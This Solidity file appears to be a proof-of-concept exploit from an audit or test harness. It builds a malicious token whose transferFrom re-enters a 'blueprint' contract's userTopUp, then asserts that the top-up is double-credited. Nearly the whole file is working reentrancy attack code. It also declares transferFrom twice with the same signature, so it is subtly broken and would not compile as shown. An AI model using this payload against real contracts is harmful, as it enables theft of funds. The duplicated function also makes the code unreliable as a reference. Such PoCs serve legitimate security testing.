// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface IBlueprintTopUp_256_L05_r1 {
    function userTopUp(address tokenAddress, uint256 amount) external;
}

contract MaliciousToken_256_L05_r1 {
    address public blueprint;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    bool private inReentry;
    uint256 public attackAmount;

    constructor(address _blueprint) {
        blueprint = _blueprint;
    }

    function attack(uint256 amount) external {
        attackAmount = amount;
        balanceOf[address(this)] = amount * 2;
        allowance[address(this)][blueprint] = type(uint256).max;
        IBlueprintTopUp_256_L05_r1(blueprint).userTopUp(address(this), amount);
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "balance");
        require(allowance[from][msg.sender] >= amount, "allowance");
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        allowance[from][msg.sender] -= amount;

        if (!inReentry) {
            inReentry = true;
            IBlueprintTopUp_256_L05_r1(blueprint).userTopUp(address(this), attackAmount);
            inReentry = false;
        }
        return true;
    }

    function totalSupply() external pure returns (uint256) { return 0; }
    function transfer(address, uint256) external pure returns (bool) { return true; }
    function approve(address, uint256) external pure returns (bool) { return true; }
    function transferFrom(address, address, uint256) external pure returns (bool) { return true; }
}

contract Exploit_256_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        MaliciousToken_256_L05_r1 token = new MaliciousToken_256_L05_r1(address(blueprint));
        _measureToken(address(token));
        _attacker(address(token));

        blueprint.addPaymentAddress(address(token));

        token.attack(100e18);

        assertEq(
            blueprint.userTopUpMp(address(token), address(token)),
            200e18,
            "reentrancy did not double-credit userTopUpMp"
        );
    }
}
